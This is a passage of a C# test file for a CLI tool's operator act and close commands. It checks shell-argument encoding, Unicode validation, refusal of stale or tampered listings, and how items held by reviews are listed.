    [InlineData("request:01X=No \"pending work\"\\", true)]
    [InlineData("utf8:a literal name", false)]
    [InlineData("@a literal name", true)]
    public void UnsafeArgumentWordsUseExplicitLosslessEncoding(string word, bool windows)
    {
        string argument = OperatorShellCommand.Quote(word, windows, out bool encoded);
        Assert.True(encoded);
        Assert.StartsWith("utf8:", argument, StringComparison.Ordinal);
        Assert.Equal(word, Encoding.UTF8.GetString(Convert.FromBase64String(argument["utf8:".Length..])));
        Assert.Equal(word, OperatorShellCommand.Decode(argument, encoded));
        Assert.Equal(argument, OperatorShellCommand.Decode(argument, encoded: false));
    }

    [Fact]
    public void APosixReplayWithTooManyValidDismissalReasonsOnlyOffersTheListing()
    {
        Assert.SkipWhen(OperatingSystem.IsWindows(), "This case checks the aggregate POSIX argument budget.");
        using var fixture = new OperatorCloseFixture();
        OperatorActTests.Request(fixture, "action");
        OperatorActListResponse sample = fixture.Api.OperatorActItems(fixture.Estate.OperatorId);
        OperatorActItem request = Assert.Single(sample.Items);
        // Each encoded reason fits by itself. Together the arguments exceed even Linux's 6 MiB ceiling.
        OperatorActItem[] items = [.. Enumerable.Range(0, 401).Select(_ =>
        {
            string id = Ulid.NewUlid().Value;
            return request with { Id = "request:" + id, Subject = request.Subject with { Id = id } };
        })];
        IEstateApi api = DispatchProxy.Create<IEstateApi, DismissalListingApi>();
        ((DismissalListingApi)api).Response = sample with { Items = items };
        string reason = new string('文', 3999) + "\u202E";
        string[] dismissals = [.. items.SelectMany(item => new[] { "--dismiss", item.Id + "=" + reason })];

        OperatorActItem[] saved = [.. items.Select(item => item with { Title = "Earlier title" })];
        string listing = JsonSerializer.Serialize(sample with { Items = saved }, ProtocolJson.Options);
        CliHarness.Outcome refused = CliHarness.RunWithOperatorInput(api, Encoding.UTF8.GetBytes(listing), ["--estate", fixture.Estate.Root, "operator", "act",
            "--ready", "--by", fixture.Estate.OperatorId, "--from", "-", .. dismissals]);

        Assert.Equal(1, refused.Code);
        Assert.Contains("argument size limit", refused.Err, StringComparison.Ordinal);
        AssertListingOnly(fixture, refused, ActPrefix(fixture, fixture.Estate.OperatorId), "supply the full original values manually");
    }

    [Theory]
    [InlineData(false)]
    [InlineData(true)]
    public void ADismissalWithAnUnpairedSurrogateAsksForValidUnicodeInput(bool encode)
    {
        using var fixture = new OperatorCloseFixture();
        RecordEnvelope request = OperatorActTests.Request(fixture, "action");
        string reason = "A reason " + (char)0xd800 + (encode ? "\u202E" : string.Empty);
        int count = fixture.Estate.Load().Records.Count;

        CliHarness.Outcome refused = Act(fixture, "--by", fixture.Estate.OperatorId, "--dismiss", $"request:{request.Id}={reason}");

        Assert.Equal(2, refused.Code);
        AssertListingOnly(fixture, refused, ActPrefix(fixture, fixture.Estate.OperatorId), "valid Unicode text");
        Assert.Equal(count, fixture.Estate.Load().Records.Count);
    }

    public class DismissalListingApi : DispatchProxy
    {
        public OperatorActListResponse Response { get; set; } = null!;

        protected override object? Invoke(MethodInfo? targetMethod, object?[]? args) => targetMethod?.Name switch
        {
            nameof(IEstateApi.OperatorActItems) => Response,
            nameof(IEstateApi.OperatorActItemsAsync) => Task.FromResult(Response),
            _ => throw new InvalidOperationException("The refusal must only read the listing."),
        };
    }

    [Fact]
    public void ANameWithFromThatNamesNoReadyItemGetsOnlyTheListingNeverAnotherItemsCommand()
    {
        // The review of round 2: a typo given with --from, and a key the runtime refuses as changed, print the listing alone, never a
        // command that signs an item the operator did not name.
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        f.Add("STEP-2");
        string listing = Save(f);
        string op = f.Estate.OperatorId;
        string list = ActPrefix(f, op);

        CliHarness.Outcome typo = Act(f, "--ready", "--select", "STEP-9", "--by", op, "--from", listing);
        Assert.Equal(1, typo.Code);
        AssertListingOnly(f, typo, list, "STEP-9 is not in this listing of ready items, nor held in it.");
        Assert.Contains("Ready items: close:STEP-1, close:STEP-2. Nothing was written.", typo.Err, StringComparison.Ordinal);

        JsonObject forged = JsonNode.Parse(File.ReadAllText(listing))!.AsObject();
        forged["items"]!.AsArray().OfType<JsonObject>().Single(i => i["id"]!.GetValue<string>() == "close:STEP-1")["key"] = "OTHER-1";
        string path = Path.Combine(f.Estate.Root, "changed-" + Records.Identity.Ulid.NewUlid().Value + ".json");
        File.WriteAllText(path, forged.ToJsonString());
        CliHarness.Outcome changed = Act(f, "--ready", "--select", "OTHER-1", "--by", op, "--from", path);
        Assert.Equal(1, changed.Code);
        AssertListingOnly(f, changed, list, "OTHER-1 is not in this listing of ready items, nor held in it.");

        CliHarness.Outcome noChoice = Act(f, "--ready", "--by", op, "--from", listing);
        AssertListingOnly(f, noChoice, list, "Use --from with a choice.");
    }

    [Fact]
    public void ARefusalOutsideAnEstatePrintsOneError()
    {
        string folder = CliHarness.TempDirectory("operator-act-no-estate");
        try
        {
            foreach (string[] arguments in new[] { new[] { "operator", "act", "--select", "STEP-1" }, ["operator", "close", "--all", "--select", "STEP-1"] })
            {
                CliHarness.Outcome refused = CliHarness.Run(["--estate", folder, .. arguments]);
                Assert.Equal(2, refused.Code);
                Assert.Single(refused.Err.Split('\n'), line => line.StartsWith("error:", StringComparison.Ordinal));
                Assert.DoesNotContain("Run:", refused.Err, StringComparison.Ordinal);
            }
        }
        finally { CliHarness.Delete(folder); }
    }

    [Fact]
    public void AListingForAPrincipalWhoIsNoOperatorNamesTheRootOperatorsCommand()
    {
        using var f = new OperatorCloseFixture(device: false);
        f.Add("STEP-1");

        CliHarness.Outcome denied = Act(f, "--ready", "--by", f.Estate.BuilderId);

        Assert.Equal(1, denied.Code);
        Assert.Contains("Only an operator performs an operator's act.", CliHarness.Unfold(denied.Err), StringComparison.Ordinal);
        string save = AssertListingOnly(f, denied, ActPrefix(f, f.Estate.OperatorId), "Choose an eligible operator with --by");
        CliHarness.Outcome listed = Execute(save, f.Estate.Root);
        Assert.True(listed.Code == 0, listed.Out + listed.Err);
        string file = Assert.Single(Directory.EnumerateFiles(f.Estate.Root, "listing-*.json"));
        using JsonDocument saved = JsonDocument.Parse(File.ReadAllText(file));
        Assert.Equal(["close:STEP-1"], saved.RootElement.GetProperty("items").EnumerateArray().Select(item => item.GetProperty("id").GetString()));
    }

    [Fact]
    public void TheActListingShowsHeldItemsApartAndHowToSaveTheListing()
    {
        using var f = new OperatorCloseFixture(device: false);
        f.Add("STEP-1");
        var held = f.Add("HELD", reviewOutcome: "findings");
        string op = f.Estate.OperatorId;

        CliHarness.Outcome human = Act(f, "--ready");

        Assert.Equal(0, human.Code);
        Assert.Contains($"Ready for {op}: 1 item\nclose:STEP-1  [close] STEP-1 result", human.Out, StringComparison.Ordinal);
        Assert.Contains($"Held for {op}: 1 item not offered until what holds it clears\nclose:HELD  [close] HELD result  held: review\n", human.Out, StringComparison.Ordinal);
        Assert.Contains($"  Subject: result {held.Result.Id} at {held.Result.ComputedHash}\n", human.Out, StringComparison.Ordinal);
        Assert.Contains($"  Held by review {held.Review.Id} at {held.Review.ComputedHash} by {held.Review.By}: findings, operator, of {held.Result.ComputedHash}\n", human.Out, StringComparison.Ordinal);
        Assert.Contains($"  Why: Every current review of this exact result must pass, and review {held.Review.Id} by {held.Review.By} has outcome findings.\n", human.Out, StringComparison.Ordinal);
        Assert.Contains($"  Clears: A passing revision of that review that supersedes it, with any remaining remarks as info findings, clears it. Prepare the review body and replace the body path in this template. Run it from the estate root — vericairn records new review --by {held.Review.By} --subject result:{held.Result.Id}:{held.Result.ComputedHash} --supersedes {held.Review.Id} --expected {held.Review.ComputedHash} --body \"<review.json>\"\n"
            + "          A corrected result can supersede this one. Meet all review requirements for the exact replacement.\n", human.Out, StringComparison.Ordinal);
        AssertSaveOnly(human.Out, ActPrefix(f));
        CliHarness.Outcome json = Act(f, "--ready", "--json");
        Assert.Equal(["close:STEP-1"], json.Json.GetProperty("items").EnumerateArray().Select(i => i.GetProperty("id").GetString()));
        var listed = Assert.Single(json.Json.GetProperty("held").EnumerateArray());
        Assert.Equal(("close:HELD", "HELD", "review", held.Result.Id), (listed.GetProperty("id").GetString(), listed.GetProperty("key").GetString(), listed.GetProperty("hold").GetString(),
            listed.GetProperty("subject").GetProperty("id").GetString()));
        Assert.Equal(held.Review.Id, Assert.Single(listed.GetProperty("reviews").EnumerateArray()).GetProperty("id").GetString());
    }

    [Theory]
    [InlineData(false)]
    [InlineData(true)]
    public void AnActOnAListingThatChangedPrintsHowToReadItAgainAndActFromIt(bool missingReady)
    {
        using var f = new OperatorCloseFixture();
        var step = f.Add("STEP-1");
        string listing = Save(f);
        string op = f.Estate.OperatorId;
        f.Review(step.Result, supersedes: step.Review.Id);
        byte[] original = File.ReadAllBytes(listing);

        string[] readiness = missingReady ? [] : ["--ready"];
        CliHarness.Outcome refused = Act(f, [.. readiness, "--select", "step-1", "--by", op, "--from", listing]);

        Assert.Equal(missingReady ? 2 : 1, refused.Code);
        string save = FirstRun(refused.Err);
        Assert.StartsWith(ActPrefix(f, op) + " --json ", save, StringComparison.Ordinal);
        string destination = SaveArgument(save);
        Assert.NotEqual(Option("--out", listing), destination);
        string then = Assert.Single(refused.Err.ReplaceLineEndings("\n").Split('\n'),
            line => line.StartsWith("then: ", StringComparison.Ordinal))["then: ".Length..];
        Assert.StartsWith($"{ActPrefix(f, op)} {destination.Replace("--out=", "--from=", StringComparison.Ordinal)} --select=step-1", then, StringComparison.Ordinal);
        Assert.Empty(f.Estate.Load().OfType("acceptance"));
        CliHarness.Outcome read = Execute(save, f.Estate.Root);
        Assert.True(read.Code == 0, read.Out + read.Err);
        Assert.Empty(read.Out);
        Assert.Equal(original, File.ReadAllBytes(listing));
        Assert.Equal(0, Execute(then, f.Estate.Root).Code);
        Assert.Equal(step.Result.Id, Assert.Single(f.Estate.Load().OfType("acceptance")).Subject!.Id);
    }

    [Fact]
    public void ARefreshCannotRebindAWorkOrderKeyToADifferentItem()
    {
        using var f = new OperatorCloseFixture();
        var step = f.Add("MS-1", kind: "milestone");
        string listing = Save(f), op = f.Estate.OperatorId;
        Assert.Equal("close:MS-1", Assert.Single(f.Api.OperatorActItems(op).Items).Id);
        f.Review(step.Result, supersedes: step.Review.Id);

        CliHarness.Outcome refused = Act(f, "--ready", "--select", "MS-1", "--by", op, "--from", listing);
        Assert.Equal(1, refused.Code);
        string save = FirstRun(refused.Err);
        string replay = Assert.Single(refused.Err.ReplaceLineEndings("\n").Split('\n'),
            line => line.StartsWith("then: ", StringComparison.Ordinal))["then: ".Length..];

        f.Accept(step.Result);
        f.Estate.Add("work-status", op, """{"status":"submitted","note":"Ready for acceptance."}""", step.Order.Reference);
        f.Estate.Add("review", f.Estate.BuilderId, JsonSerializer.Serialize(new { independence = "independent-agent", outcome = "pass",
            summary = "Inspected the exact milestone.", findings = Array.Empty<string>() }), step.Order.Reference);
        Assert.Equal("milestone-acceptance:" + step.Order.Id, Assert.Single(f.Api.OperatorActItems(op).Items).Id);
        Assert.Equal(0, Execute(save, f.Estate.Root).Code);
        CliHarness.Outcome retried = Execute(replay, f.Estate.Root);

        Assert.DoesNotContain(f.Estate.Load().OfType("acceptance"), a => a.Subject?.Id == step.Order.Id);
        Assert.Equal(1, retried.Code);
        Assert.Contains("now names a different item", retried.Err, StringComparison.Ordinal);
        Assert.DoesNotContain("\nthen: ", retried.Err, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("act")]
    [InlineData("close")]
    public async Task ACorrectionForAListingReadFromStandardInputCarriesItsReplacement(string verb)
    {
        using var f = new OperatorCloseFixture();
        var step = f.Add("STEP-1");
        string op = f.Estate.OperatorId;
        bool act = verb == "act";
        string listing = act ? File.ReadAllText(Save(f)) : Close(f, "--json").Out;
        f.Review(step.Result, supersedes: step.Review.Id);
        string[] readiness = act ? ["--ready"] : [];

        CliHarness.Outcome refused = await OperatorNativeCommandLineTests.RunCli(f.Estate.Root,
            ["--estate", f.Estate.Root, "operator", verb, .. readiness, "--select", "close:step-1", "--by", op, "--from", "-"], listing);

        Assert.Equal(1, refused.Code);
        Assert.Empty(f.Estate.Load().OfType("acceptance"));
        string command = $"{Prefix(f)} operator {verb}";
        string save = FirstRun(refused.Err);
        Assert.StartsWith((act ? ActPrefix(f, op) : command) + " --json ", save, StringComparison.Ordinal);
        string from = SaveArgument(save).Replace("--out=", "--from=", StringComparison.Ordinal);
        Assert.EndsWith(".json", from.TrimEnd('\'', '"'), StringComparison.Ordinal);
        string follow = act ? $"{ActPrefix(f, op)} {from} --select=close:step-1"
            : $"{command} {from} --select=close:step-1 --by={op}";
        Assert.Contains("\nthen: " + follow, refused.Err, StringComparison.Ordinal);
        Assert.DoesNotContain(" --from=-", refused.Err, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("act")]
    [InlineData("close")]
    public async Task AStaleEmbeddedListingKeepsItsRuntimeInBothReplayLines(string verb)
    {
        using var fixture = new OperatorCloseFixture();
        var step = fixture.Add("STEP-1");
        string by = fixture.Estate.OperatorId;
        bool act = verb == "act";
        string listing = act ? Act(fixture, "--ready", "--by", by, "--json").Out : Close(fixture, "--json").Out;
        fixture.Review(step.Result, supersedes: step.Review.Id);
        string[] readiness = act ? ["--ready"] : [];

        CliHarness.Outcome refused = await OperatorNativeCommandLineTests.RunCli(fixture.Estate.Root,
            ["--embedded", "--estate", fixture.Estate.Root, "operator", verb, .. readiness, "--by", by, "--select", "STEP-1", "--from", "-"], listing);

        Assert.Equal(1, refused.Code);
        Assert.Contains(" --embedded", FirstRun(refused.Err), StringComparison.Ordinal);
        string replay = Assert.Single(refused.Err.ReplaceLineEndings("\n").Split('\n'), line => line.StartsWith("then: ", StringComparison.Ordinal));
        Assert.Contains(" --embedded", replay, StringComparison.Ordinal);
        Assert.DoesNotContain(" --from=-", replay, StringComparison.Ordinal);
        Assert.Empty(fixture.Estate.Load().OfType("acceptance"));
    }

    [Fact]
    public void CloseDoesNotOfferSigningCommandsForAnIneligibleSigner()
    {
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        string builder = f.Estate.BuilderId;
        int before = f.Estate.Load().Records.Count;

        CliHarness.Outcome refused = Close(f, "--all", "--select", "STEP-1", "--by", builder);

        Assert.Equal(2, refused.Code);
        AssertListingOnly(f, refused, $"{Prefix(f)} operator close", "Choose an eligible operator with --by");
        Assert.Equal(before, f.Estate.Load().Records.Count);
    }

    [Theory]
    [InlineData("act", "missing")]
    [InlineData("act", "invalid-json")]
    [InlineData("act", "utf16")]
    [InlineData("close", "missing")]
    [InlineData("close", "invalid-json")]
    [InlineData("close", "utf16")]
    public void AnUnreadableSavedListingOffersAReadOnlyLiveRefresh(string verb, string form)
    {
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        string op = f.Estate.OperatorId;
        string path = Path.Combine(f.Estate.Root, "old listing.json");
        bool act = verb == "act";
        if (form == "invalid-json")
            File.WriteAllText(path, "[");
        if (form == "utf16")
            File.WriteAllText(path, act ? Act(f, "--ready", "--by", op, "--json").Out : Close(f, "--json").Out, Encoding.Unicode);
        byte[]? original = File.Exists(path) ? File.ReadAllBytes(path) : null;
        int before = f.Estate.Load().Records.Count;
        string[] args = ["--select", "STEP-1", "--by", op, "--from", path];

        CliHarness.Outcome refused = act ? Act(f, ["--ready", .. args]) : Close(f, args);

        string run = AssertListingOnly(f, refused, act ? ActPrefix(f, op) : $"{Prefix(f)} operator close",
            "Supply a readable UTF-8 JSON listing with --from");
        Assert.EndsWith(".json", SaveArgument(run).TrimEnd('\'', '"'), StringComparison.Ordinal);
        Assert.DoesNotContain(Option("--out", path), run, StringComparison.Ordinal);
        Assert.Equal(original, File.Exists(path) ? File.ReadAllBytes(path) : null);
        Assert.Equal(before, f.Estate.Load().Records.Count);
    }

    [Theory]
    [InlineData("act")]
    [InlineData("close")]
    public void AnUnreadableStdinListingAsksForTheOriginalAndOffersOnlyALiveRefresh(string verb)
    {
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        string op = f.Estate.OperatorId;
        bool act = verb == "act";
        string[] readiness = act ? ["--ready"] : [];

        CliHarness.Outcome refused = CliHarness.RunWithOperatorInput(f.Api, [0x5b],
            ["--estate", f.Estate.Root, "operator", verb, .. readiness, "--select", "STEP-1", "--by", op, "--from", "-"]);

        AssertListingOnly(f, refused, act ? ActPrefix(f, op) : $"{Prefix(f)} operator close", "original listing on standard input");
    }

    [Fact]
    public void CloseListsHeldStepsApartAcceptsTheActsItemIdAndAsksForAnUnambiguousChoice()
    {
        using var f = new OperatorCloseFixture();
        var step = f.Add("STEP-1");
        var held = f.Add("HELD", reviewOutcome: "findings");
        string op = f.Estate.OperatorId;
        string list = $"{Prefix(f)} operator close";

        CliHarness.Outcome listed = Close(f);
        Assert.Equal(0, listed.Code);
        Assert.Contains("Held: 1 item not offered until what holds it clears\nclose:HELD  [close] HELD result  held: review\n", listed.Out, StringComparison.Ordinal);
        Assert.Contains($"  Why: Every current review of this exact result must pass, and review {held.Review.Id} by {held.Review.By} has outcome findings.\n", listed.Out, StringComparison.Ordinal);
        AssertSaveOnly(listed.Out, list);
        Assert.Equal("HELD", Assert.Single(Close(f, "--json").Json.GetProperty("held").EnumerateArray()).GetProperty("key").GetString());

        CliHarness.Outcome refused = Close(f, "--select", "HELD", "--select", "close:step-1", "--by", op);
        Assert.Equal(1, refused.Code);
        Assert.Contains($"HELD is held, not offered (close:HELD). Every current review of this exact result must pass, and review {held.Review.Id}", refused.Err, StringComparison.Ordinal);
        Assert.Contains("Ready to close: STEP-1. Nothing was written.", refused.Err, StringComparison.Ordinal);
        AssertListingOnly(f, refused, list, "Choose again from the fresh listing.");

        CliHarness.Outcome anonymous = Close(f, "--select", "STEP-1");
        Assert.Equal(2, anonymous.Code);
        AssertListingOnly(f, anonymous, list, "A selection requires --by <operator>");
        foreach (string[] arguments in new[] { new[] { "--all", "--select", "STEP-1", "--by", op }, ["--all", "--select", "STEP-1"] })
        {
            CliHarness.Outcome both = Close(f, arguments);
            Assert.Equal(2, both.Code);
            AssertListingOnly(f, both, list, "Use either --select or --all.");
        }

        CliHarness.Outcome repeated = Close(f, "--select", "STEP-1", "--select", "step-1");
        Assert.Equal(2, repeated.Code);
        AssertListingOnly(f, repeated, list, "Select each work-order key once.");
        string path = Path.Combine(f.Estate.Root, "closing.json");
        File.WriteAllText(path, Close(f, "--json").Out);
        AssertListingOnly(f, Close(f, "--from", path), list, "Use --from with --select or --all.");

        Assert.Equal(0, Close(f, "--select", "close:step-1", "--by", op).Code);
        Assert.Equal(step.Result.Id, Assert.Single(f.Estate.Load().OfType("acceptance")).Subject!.Id);
    }

    private static string Prefix(OperatorCloseFixture f) => "vericairn " + Option("--estate", f.Estate.Root);

    private static string ActPrefix(OperatorCloseFixture f, string? by = null) =>
        $"{Prefix(f)} operator act --ready" + (by is null ? string.Empty : " " + Option("--by", by));

    private static string Option(string name, string value) => OperatorShellCommand.QuoteOption(name, value, OperatingSystem.IsWindows(), out _);

    private static string SaveArgument(string line) => line[(line.IndexOf(" --json ", StringComparison.Ordinal) + " --json ".Length)..];

    private static string Quote(string value) => OperatorShellCommand.Quote(value, OperatingSystem.IsWindows(), out _);

    // The command after the first "Run: ".
    private static string FirstRun(string error)
    {
        string line = Assert.Single(error.Replace("\r\n", "\n", StringComparison.Ordinal).Split('\n'), l => l.StartsWith("Run: ", StringComparison.Ordinal));
        return line["Run: ".Length..];
    }

    private static CliHarness.Outcome Execute(string command, string workingDirectory)
    {
        Assert.StartsWith("vericairn ", command, StringComparison.Ordinal);
        return OperatorNativeCommandLineTests.RunPrinted(command, workingDirectory).GetAwaiter().GetResult();
    }

    private static string[] PosixWords(string arguments)
    {
        var start = new ProcessStartInfo("/bin/sh")
        {
            ArgumentList = { "-c", "printf '%s\\0' " + arguments },
            UseShellExecute = false,
            RedirectStandardOutput = true,
            StandardOutputEncoding = Encoding.UTF8,
        };
        start.Environment.Clear();
        start.Environment["VERICAIRN_OPERATOR_SHELL_TEST"] = "fixture";
        using Process process = Process.Start(start)!;
        string output = process.StandardOutput.ReadToEnd();
        process.WaitForExit();
        Assert.Equal(0, process.ExitCode);
        return output.Split('\0')[..^1];
    }

    // A step whose completed result no one has reviewed yet.
    private static void Unreviewed(OperatorCloseFixture f, string key)
    {
        var step = f.Add(key);
        f.Result(step.Attempt, supersedes: step.Result.Id);
    }

    // A submitted milestone held by an agent's review with findings; its acceptance's id.
    private static string Milestone(OperatorCloseFixture f, string title = "Finish MS-9")
    {
        RecordEnvelope order = f.Estate.Add("work-order", f.Estate.OperatorId, JsonSerializer.Serialize(new
        {
            key = "MS-9", kind = "milestone", title, intent = "Produce the milestone.", scope = MilestoneScope,
            exitQuestion = "Is MS-9 complete?", inputs = Array.Empty<string>(), deliverables = MilestoneDeliverables,
        }));
        f.Estate.Add("work-status", f.Estate.OperatorId, """{"status":"submitted","note":"Ready for acceptance."}""", order.Reference);
        f.Estate.Add("review", f.Estate.BuilderId, JsonSerializer.Serialize(new { independence = "independent-agent", outcome = "findings", summary = "Inspected the exact milestone.", findings = Array.Empty<string>() }), order.Reference);
        return "milestone-acceptance:" + order.Id;
    }

    // A release candidate held by an agent's review with findings.
    private static RecordEnvelope Candidate(OperatorCloseFixture f)
    {
        RecordEnvelope product = f.Estate.Add("product", f.Estate.OperatorId, """{"name":"Example","slug":"example","summary":"A product.","editions":[{"name":"Community","slug":"community","summary":"Free."}],"surfaces":[{"name":"CLI","slug":"cli","summary":"Command line."}]}""");
        RecordEnvelope candidate = f.Estate.Add("release", f.Estate.OperatorId, $$"""{"version":"1.0.0","status":"candidate","repository":"Example/example","commit":"{{new string('1', 40)}}","artifacts":[{"name":"example.zip","hash":"sha256:{{new string('1', 64)}}","bytes":10,"platform":"linux-x64"}],"recordFormat":{"reads":[1,2,3],"writes":3},"evidence":[],"qualified":[],"signing":"unsigned developer build","limitations":[]}""", product.Reference);
        f.Estate.Add("review", f.Estate.BuilderId, JsonSerializer.Serialize(new { independence = "independent-agent", outcome = "findings", summary = "Inspected the exact candidate.", findings = Array.Empty<string>() }), candidate.Reference);
        return candidate;
    }

    // The listing the operator read, saved as operator act --ready --json writes it.
    private static string Save(OperatorCloseFixture f)
    {
        string path = Path.Combine(f.Estate.Root, "listing-" + Records.Identity.Ulid.NewUlid().Value + ".json");
        CliHarness.Outcome listed = Act(f, "--ready", "--by", f.Estate.OperatorId, "--json");
        Assert.Equal(0, listed.Code);
        File.WriteAllText(path, listed.Out);
        return path;
    }

    private static CliHarness.Outcome Act(OperatorCloseFixture fixture, params string[] arguments) =>
        CliHarness.RunWithApi(fixture.Api, null, ["--estate", fixture.Estate.Root, "operator", "act", .. arguments]);

    private static CliHarness.Outcome Close(OperatorCloseFixture fixture, params string[] arguments) =>
        CliHarness.RunWithApi(fixture.Api, null, ["--estate", fixture.Estate.Root, "operator", "close", .. arguments]);
}
